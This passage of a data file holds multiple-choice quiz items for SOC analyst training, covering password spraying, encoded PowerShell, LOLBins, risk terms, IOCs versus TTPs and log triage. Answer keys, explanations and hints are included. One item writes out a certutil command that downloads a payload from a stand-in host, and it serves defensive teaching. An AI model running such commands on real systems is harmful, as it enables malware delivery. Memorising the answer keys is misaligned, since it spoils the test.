          'Password spraying — and the single success warrants immediate investigation',
          'Five hundred employees accidentally mistyping passwords in the same window',
          'A routine calendar-sync daemon renewing expired background tokens normally',
          'An edge firewall ACL rule silently dropping legitimate outbound web flows',
        ],
        answer: 0,
        explain: 'Password spraying tries one common password across hundreds of distinct accounts to stay below per-account lockout thresholds. That trailing success likely marks a compromised account — investigate immediately.',
        hint: 'Look at the pattern across distinct accounts, not just the single success.',
      },
    ],
  },
  {
    id: 'm0-06',
    questions: [
      {
        q: 'What does `powershell -enc <base64 blob>` mean when you read it in endpoint telemetry?',
        options: [
          'PowerShell encrypted local user documents using a symmetric Base64 cipher',
          'PowerShell was passed a Base64-encoded command to decode and execute directly',
          'The Base64 string holds a Windows NTLM password hash awaiting verification',
          'Windows Defender triggered an automated removal of the PowerShell engine',
        ],
        answer: 1,
        explain: '`-enc` (`-EncodedCommand`) accepts Base64-encoded UTF-16LE commands, decodes them, and runs them. It is encoding, not encryption — decode it safely in a lab tool to inspect intent before escalating.',
        hint: 'The switch says "decode and run."',
      },
      {
        q: '`certutil -urlcache -f http://bad.example/p.exe C:\\Users\\Public\\p.exe` — what is this line doing?',
        options: [
          'Verifying the digital X.509 signature attached to local binary `p.exe`',
          'Publishing an internal root certificate into Windows public trust stores',
          'Abusing a built-in certificate tool to download a remote payload to disk',
          'Flushing expired CRL certificate caches from the local Windows directory',
        ],
        answer: 2,
        explain: '`certutil` is a signed Windows utility with download switches (`-urlcache -f`) abused as a living-off-the-land binary (LOLBin) to pull remote payloads into writable folders like `C:\\Users\\Public`.',
        hint: 'Read the URL and the destination path — that is where intent lives.',
      },
      {
        q: 'Why do both administrators and attackers prefer scripts over manual GUI clicking?',
        options: [
          'Script interpreters stay completely invisible to every endpoint EDR agent',
          'Windows operating systems cannot record script execution in any audit log',
          'Interactive mouse input is disabled by default across all server consoles',
          'Scripts repeat reliably, run unattended, and scale across many endpoints',
        ],
        answer: 3,
        explain: 'Scripts are "commands that travel": consistent, schedulable off-hours, and fleet-scalable — equally valuable to IT admins and intruders. Scripts ARE logged via command-line auditing and PowerShell Script Block Logging (EID 4104).',
        hint: 'What do you get from "commands that travel"?',
      },
      {
        q: 'What is the safest professional habit when handed an encoded command line from an alert?',
        options: [
          'Decode it statically in an isolated analysis tool to read intent first',
          'Execute it inside a local desktop shell to observe immediate file output',
          'Paste the raw decoded string straight into public web search engines now',
          'Close the ticket untouched because encoded switches signal admin tooling',
        ],
        answer: 0,
        explain: 'Base64 is trivial to decode safely without executing anything — reading beats detonating. Running unknown code risks infection, pasting secrets/internal URLs into public search leaks data, and assuming `-enc` is benign misses classic malware.',
        hint: 'Decode is not execute.',
      },
      {
        q: 'Which analogy correctly parses a command line as a sentence for triage?',
        options: [
          'Program = subject, switches = main verbs, targets/paths = descriptive adjectives',
          'Program = verb, switches = adverbs, arguments (URLs, paths) = target objects',
          'Command lines lack grammatical structure and must be memorized verbatim whole',
          'Switches are optional decorative suffixes that never alter execution behavior',
        ],
        answer: 1,
        explain: 'The executable acts (verb), switches modify *how* it behaves (adverbs), and arguments name *what* it acts on (URLs, files, accounts — objects) where malicious intent usually lives.',
        hint: 'Verb, adverb, object.',
      },
    ],
  },
  {
    id: 'm0-07',
    questions: [
      {
        q: 'Match the core risk term: "a weakness that makes an attack possible" is a…',
        options: [
          'Threat — an adversary capability or actor seeking to cause damage',
          'Control — a safeguard deployed to lower likelihood or limit impact',
          'Vulnerability — a flaw, gap, or misconfiguration exploitable by threats',
          'Incident — a confirmed event violating security policy or operations',
        ],
        answer: 2,
        explain: 'A vulnerability is the weakness (unpatched service, weak auth, exposed port). Threats exploit vulnerabilities; controls reduce risk; incidents are confirmed security events.',
        hint: 'Threat exploits ___.',
      },
      {
        q: 'Which control category best describes the core day-to-day mission of a SOC?',
        options: [
          'Preventive — blocking every external intrusion before initial packet arrival',
          'Directive — drafting enterprise corporate HR and acceptable-use policies',
          'Physical — managing badge turnstiles, fencing, and datacenter door guards',
          'Detective — monitoring telemetry, triaging alerts, and spotting active threats',
        ],
        answer: 3,
        explain: 'The SOC watches telemetry, investigates alerts, and confirms intrusions — making it primarily a detective control (plus early response coordination). Firewalls/MFA are preventive; policies are directive; locks/guards are physical.',
        hint: 'What does a SOC actually do with events?',
      },
      {
        q: 'Why are patching, phishing-resistant MFA, and tested backups called the highest-value basics?',
        options: [
          'They close entire attack classes: known exploits, stolen passwords, and ransom',
          'International statutes mandate those exact three controls in every industry',
          'Together they make monitoring, firewalls, and endpoint agents unnecessary',
          'They represent the lowest software license cost items in IT budgets today',
        ],
        answer: 0,
        explain: 'Each eliminates a whole attack class: patching removes known exploitable flaws, strong MFA defeats credential reuse/theft, and tested offline backups turn ransomware devastation into recoverable downtime — complementing defense in depth.',
        hint: 'Think in attack classes, not individual alerts.',
      },
      {
        q: 'Which sentence is written in the professional "evidence before verdict" triage style?',
        options: [
          'The user definitely clicked the phishing link and handed over their password',
          'Mail logs show open 40s post-delivery; credential entry is not visible here',
          'This alert is obviously a harmless false positive and should close untouched',
          'Nothing suspicious occurred during the window; treat this rule as pure noise',
        ],
        answer: 1,
        explain: 'Professional SOC writing separates observed facts from unknowns and verdicts — naming the exact artifact/timestamp and stating visibility limits. The other three jump to unsupported conclusions.',
        hint: 'Which one separates observation from conclusion?',
      },
      {
        q: 'Is the simplified expression `risk = threat × vulnerability × impact` a universal standard formula?',
        options: [
          'Yes — it is mandated verbatim across ISO 27001 and NIST SP 800-30 audits',
          'Yes — every factor resolves to exact integers multiplied in every SOC tool',
          'No — it is a thinking heuristic; formal risk models use richer structured scales',
          'No — formal risk scoring calculates solely exploit likelihood without impact',
        ],
        answer: 2,
        explain: 'The triple product is a useful mental aid for prioritizing discussions, not a mandated mathematical equation. Formal frameworks (NIST, ISO) rely on structured qualitative/quantitative models.',
        hint: 'Heuristic or standard?',
      },
    ],
  },
  {
    id: 'm0-08',
    questions: [
      {
        q: 'Sort the SOC pipeline correctly from raw telemetry to coordinated response:',
        options: [
          'Event → detection → alert → triage → incident',
          'Alert → event → incident → detection → triage',
          'Incident → alert → event → detection → triage',
          'Detection → incident → event → alert → triage',
        ],
        answer: 0,
        explain: 'Systems emit raw events; detections match patterns and emit alerts; analysts triage alerts against context; confirmed serious true positives escalate into coordinated incidents.',
        hint: 'The machine writes first; the human judges in the middle.',
      },
      {
        q: 'What is the key operational limitation of a tactical IOC such as a malicious domain?',
        options: [
          'SIEM search engines cannot query domain strings across historical log indexes',
          'It decays quickly as adversaries rotate cheap infrastructure to fresh domains',
          'It captures durable adversary behavior rather than concrete wire observables',
          'It applies exclusively to Windows endpoints and never matches Linux traffic',
        ],
        answer: 1,
        explain: 'IOCs are concrete, fast to sweep across logs, and platform-independent — but perishable, because attackers spin up new IPs, domains, and hashes cheaply.',
        hint: 'What happens to attacker infrastructure next week?',
      },
      {
        q: 'Why does a TTP-based detection age more slowly than an IOC-based blocklist?',
        options: [
          'TTPs are cryptographically pinned inside OS kernels and cannot be changed',
          'International cyber treaties bar actors from updating observed technique IDs',
          'Changing human habits and toolchains costs far more than buying fresh domains',
          'TTPs apply solely to nation-state groups that reuse identical code forever',
        ],
        answer: 2,
        explain: 'On the Pyramid of Pain, rotating hashes/domains takes minutes; retooling playbooks and retraining operators to abandon a TTP imposes real operational cost — making behavioral detections far more durable.',
        hint: 'Which is cheaper to replace: a domain or a habit?',
      },
      {
        q: 'Parse this record into triage buckets — `2026-03-14 02:31:07 | EventID 4624 | Account: CORP\\jchen | LogonType 3 | Source: 10.1.4.88` — which bucket is `LogonType 3`?',
        options: [
          'When — the UTC timestamp pinpointing when the authentication occurred',
          'Who — the domain account principal executing the authentication attempt',
          'Outcome — whether the authentication attempt returned success or failure',
          'What — the logon mechanism (network logon, no interactive keyboard seat)',
        ],
        answer: 3,
        explain: 'LogonType 3 identifies the *kind* of logon (network/SMB/WMI, non-interactive) — independent of the event ID outcome (`4624` = success, `4625` = failure), timestamp (when), and account (who).',
        hint: 'Type describes the kind of action, not its result.',
      },
      {
        q: 'A "scanning" alert fires, and the change calendar confirms the security team\u2019s scheduled vulnerability scan. What is the right classification?',
        options: [
          'Benign true positive — authorized behavior occurred; document and close out',
          'False positive — the rule logic is broken and must be deleted immediately',
          'True positive — escalate every internal port scan directly to P1 response',
          'Duplicate — silence all alerts emitted during maintenance windows blindly',
        ],
        answer: 0,
        explain: 'The rule worked accurately because real scanning traffic occurred — making it a **benign true positive (BTP)**, not a false positive. Document the matching change ticket and close (or tune a scoped exclusion), keeping real scanning covered.',
        hint: 'It happened, it was detected, and it was allowed.',
      },
    ],
  },
]
